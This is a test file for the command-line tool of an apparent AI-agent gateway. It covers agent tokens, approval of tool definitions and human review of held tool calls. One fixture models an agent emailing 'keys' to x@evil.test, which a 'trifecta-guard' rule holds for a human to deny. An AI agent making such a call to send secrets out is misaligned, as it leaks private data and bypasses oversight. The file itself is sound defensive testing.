import { afterAll, beforeAll, describe, expect, inject, it } from "vitest";
import { createStore, type Store } from "@aaf/store";
import { createTestDatabase, type TestDatabase } from "@aaf/store/testing";
import {
  agentsCreate,
  agentsList,
  agentsRevoke,
  approvalsDecide,
  approvalsList,
  approvalsShow,
  CliError,
  toolsDecide,
  toolsList,
  type Io,
} from "../src/commands.js";

let db: TestDatabase;
let store: Store;
let lines: string[];
const io: Io = { out: (line = "") => lines.push(line) };

beforeAll(async () => {
  db = await createTestDatabase(inject("adminDatabaseUrl"));
  store = createStore(db.pool);
});

afterAll(async () => {
  await db.drop();
});

const run = async (fn: () => Promise<void>) => {
  lines = [];
  await fn();
  return lines.join("\n");
};

describe("aaf agents", () => {
  it("create prints a working token once", async () => {
    const output = await run(() => agentsCreate(store, io, "cli-agent", "CLI agent"));
    const token = /aaf_[A-Za-z0-9_-]{43}/.exec(output)?.[0];
    expect(token).toBeDefined();
    expect(await store.agents.authenticate(token!)).toBe("cli-agent");
  });

  it("list and revoke", async () => {
    expect(await run(() => agentsList(store, io))).toContain("cli-agent");
    await run(() => agentsRevoke(store, io, "cli-agent"));
    expect(await run(() => agentsList(store, io))).toMatch(/cli-agent\s+revoked/);
    await expect(agentsRevoke(store, io, "nobody")).rejects.toThrow(CliError);
  });
});

describe("aaf tools approve", () => {
  const observe = (hashChar: string, flags: string[] = []) =>
    store.tools.observe(
      {
        toolName: "email__send_email",
        definitionHash: hashChar.repeat(64),
        definition: { v: hashChar },
        flags,
      },
      false,
    );

  it("approves the single pending definition", async () => {
    await observe("a");
    const output = await run(() =>
      toolsDecide(store, io, "approved", "email__send_email", undefined, "alice"),
    );
    expect(output).toContain("Approved email__send_email @ aaaaaaaaaaaa");
  });

  it("refuses to guess when several definitions are pending", async () => {
    await observe("b", ["pseudo_tag"]);
    await observe("c");
    await expect(
      toolsDecide(store, io, "approved", "email__send_email", undefined, "alice"),
    ).rejects.toThrow(/2 pending definitions.*bbbbbbbbbbbb.*cccccccccccc/);
  });

  it("decides by hash prefix and warns about flags", async () => {
    const output = await run(() =>
      toolsDecide(store, io, "rejected", "email__send_email", "bbbb", "alice"),
    );
    expect(output).toContain("Warning: this definition was flagged: pseudo_tag");
    expect(output).toContain("Rejected");
    expect(await run(() => toolsList(store, io, "pending"))).toContain("cccccccccccc");
  });

  it("validates --status", async () => {
    await expect(toolsList(store, io, "maybe")).rejects.toThrow(/--status/);
  });
});

describe("aaf approvals", () => {
  const SESSION = "44444444-4444-4444-8444-444444444444";
  let id: string;

  beforeAll(async () => {
    await store.agents.create("held-agent", "Held");
    await store.sessions.create(SESSION, "held-agent", null);
    id = (
      await store.approvals.openOrAttach({
        sessionId: SESSION,
        agentId: "held-agent",
        tool: "email__send_email",
        args: { to: "x@evil.test", body: "keys" },
        bindingHash: "9".repeat(64),
        ruleId: "trifecta-guard",
        reason: "needs a human",
        policyVersion: "abc123abc123",
        sessionSummary: { private_data_seen: true },
        ttlSeconds: 600,
      })
    ).id;
  });

  it("lists pending requests and shows the exact call", async () => {
    expect(await run(() => approvalsList(store, io))).toContain(id.slice(0, 8));
    const shown = await run(() => approvalsShow(store, io, id.slice(0, 8)));
    expect(shown).toContain('"to": "x@evil.test"');
    expect(shown).toContain("trifecta-guard");
    expect(shown).toContain('"private_data_seen": true');
  });

  it("denies by id prefix, and cannot decide twice", async () => {
    const out = await run(() =>
      approvalsDecide(store, io, "denied", id.slice(0, 8), "alice", "no"),
    );
    expect(out).toContain("Denied email__send_email for held-agent");
    await expect(approvalsDecide(store, io, "approved", id, "alice")).rejects.toThrow(
      /not pending/,
    );
  });

  it("rejects unknown ids and bad statuses", async () => {
    await expect(approvalsShow(store, io, "ffffffff")).rejects.toThrow(CliError);
    await expect(approvalsList(store, io, "maybe")).rejects.toThrow(/--status/);
  });
});
